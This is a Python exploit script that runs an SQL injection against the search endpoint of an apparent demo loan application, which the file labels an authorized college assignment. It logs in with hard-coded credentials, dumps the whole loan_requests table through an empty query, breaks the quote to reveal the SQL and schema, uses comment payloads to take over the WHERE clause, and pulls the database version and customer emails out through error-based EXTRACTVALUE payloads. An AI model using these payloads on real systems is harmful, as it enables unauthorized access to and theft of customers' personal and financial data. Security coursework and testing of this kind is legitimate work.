#!/usr/bin/env python3
"""
Task 1 - SQL Injection (Loan search)  --  Flexicred demo (s15), authorized college assignment.

Target : GET /api/requests/search?q=<input>
Root   : server builds  ... WHERE applicant_name LIKE '%<input>%'  by string concatenation.
Theme  : "no input is also an input" -> empty q= becomes LIKE '%%' and returns the whole table.

Usage  : python3 task1_sqli.py
Creds  : sarthi.darji8 / REDACTED_PASSWORD  (verified demo customer)
"""
import subprocess, json, urllib.parse, re, sys

IP   = "203.0.113.10"
H     = "s15.loan.flexicred.world"
JAR  = "/tmp/task1.jar"
USER = "sarthi.darji8"
PASS = "REDACTED_PASSWORD"


def curl(args, timeout=25):
    return subprocess.run(args, capture_output=True, text=True, timeout=timeout).stdout


def login():
    out = curl(["curl", "-sk", "-m", "20", "-c", JAR, "--resolve", f"{H}:443:{IP}",
                "-H", "content-type: application/json",
                "-d", json.dumps({"username": USER, "password": PASS, "admin": False}),
                f"https://{H}/api/auth/login"])
    ok = '"role"' in out
    print(f"[login] {USER} -> {'OK (session cookie set)' if ok else 'FAILED'}")
    return ok


def search(raw_q):
    """Send a raw (already-decided) value for q and return (http_code, body)."""
    q = urllib.parse.quote(raw_q, safe="")
    out = curl(["curl", "-sk", "-m", "20", "--path-as-is", "--resolve", f"{H}:443:{IP}",
                "-b", JAR, "-o", "-", "-w", "\n%{http_code}",
                f"https://{H}/api/requests/search?q={q}"])
    body, _, code = out.rpartition("\n")
    return code.strip(), body


def leak(expr):
    """Error-based extraction via EXTRACTVALUE/XPATH. Returns leaked string or None."""
    code, body = search(f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#")
    m = re.search(r"XPATH syntax error: '~?([^']*)'", body)
    return m.group(1) if m else None


def banner(t):
    print("\n" + "=" * 70 + f"\n{t}\n" + "=" * 70)


def main():
    if not login():
        sys.exit(1)

    banner("STEP 0  Baseline - a normal keyword search")
    code, body = search("Demo")
    rows = json.loads(body)
    print(f"q=Demo            -> HTTP {code}, {len(rows)} rows (keyword match only)")

    banner("STEP 1  'No input is also an input'  (empty q=)")
    code, body = search("")
    rows = json.loads(body)
    print(f"q=  (EMPTY)       -> HTTP {code}, {len(rows)} rows")
    print("   The empty value becomes  LIKE '%%'  -> the ENTIRE loan_requests table is returned.")
    print("   Sample leaked rows (other customers' loan data):")
    for r in rows[:4]:
        print("     ", json.dumps(r, ensure_ascii=False))

    banner("STEP 2  Proof of injection - break the quote  (q=' )")
    code, body = search("'")
    m = re.search(r"\[([^\]]*LIKE[^\]]*)\]", body)
    print(f"q='               -> HTTP {code}  (BadSqlGrammarException)")
    if m:
        print("   Server reflected the exact query it tried to run:")
        print("     " + m.group(1))
        print("   -> input is concatenated, and the backend schema 'shop_s15' is disclosed.")

    banner("STEP 3  Logic control - inline comment break-out")
    for payload, note in [("Demo'-- -", "true-ish, comments out trailing %'"),
                          ("zzz'-- -", "no match -> empty list, proves we control the WHERE")]:
        code, body = search(payload)
        print(f"q={payload!r:12} -> HTTP {code}, body={body[:40]}   ({note})")

    banner("STEP 4  Data exfiltration - error-based (EXTRACTVALUE)")
    print(f"   DB version      : {leak('@@version')}")
    print(f"   current schema  : shop_s15   (disclosed in Step 2)")
    print(f"   customers count : {leak('(SELECT COUNT(*) FROM shop_s15.customers)')}")
    hx = leak("(SELECT HEX(SUBSTRING(email,1,14)) FROM shop_s15.customers LIMIT 1)")
    try:
        email = bytes.fromhex(hx).decode("utf-8", "replace")
    except Exception:
        email = hx
    print(f"   leaked email[0] : {email}…   (EXTRACTVALUE caps ~32 chars; dump.py chunks full values)")

    print("\n[done] SQL injection confirmed on GET /api/requests/search?q=")


if __name__ == "__main__":
    main()
